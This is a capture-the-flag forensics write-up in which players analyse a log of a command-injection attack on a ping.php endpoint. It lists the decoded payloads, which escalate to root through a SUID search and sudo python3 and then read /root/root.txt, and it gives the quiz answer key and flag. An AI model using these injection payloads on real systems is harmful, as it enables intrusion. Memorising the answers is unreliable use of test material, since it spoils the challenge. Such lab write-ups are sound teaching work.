# Logs 2

**Category:** Forensics  
**Points:** 100  
**Author:** cortex

## Description

Following that first probe, an intruder used URL-encoded separators to find and abuse a misconfigured SUID binary. Analyze Tank's diagnostics log stream to see how they popped root.

## Connection

```
nc <host> 2002
```

## Files

Given to players:

- `network.logs`

Author files (not given to players):

- `docker/ (Dockerfile, docker-compose.yml, launch.sh, quest.sh, ynetd)`
- `flag.txt`

## Solution

The service asks the questions one after another. It shows a format hint (`*` for every letter or digit) and allows 3 wrong attempts per question. Answers are not case-sensitive.

The raw `;` gets a 400. The encoded `%3B` works. URL-decoded, the attack chain is:

```
/ping.php?host=127.0.0.1;whoami
/ping.php?host=127.0.0.1;pwd
/ping.php?host=127.0.0.1;ls -la /var/www/html
/ping.php?host=127.0.0.1;find / -perm -4000 2>/dev/null
/ping.php?host=127.0.0.1;sudo /usr/bin/python3 -c 'import os; os.setuid(0); os.system("whoami")'
/ping.php?host=127.0.0.1;sudo /usr/bin/python3 -c 'import os; os.setuid(0); os.system("cat /root/root.txt")'
```

| # | Question | Answer |
|---|----------|--------|
| 1 | URL-encoded command separator | `%3B` |
| 2 | Directory listed in the 5th entry | `/var/www/html` |
| 3 | Utility + flag used to find SUID binaries | `find / -perm -4000` |
| 4 | Interpreter used with sudo | `/usr/bin/python3` |
| 5 | Command run to confirm root | `whoami` |
| 6 | Final sensitive file read | `/root/root.txt` |

## Flag

```
cr4ckout{ju5t_g3t_r34dy_f0rth3_n3XT_0N3!?}
```
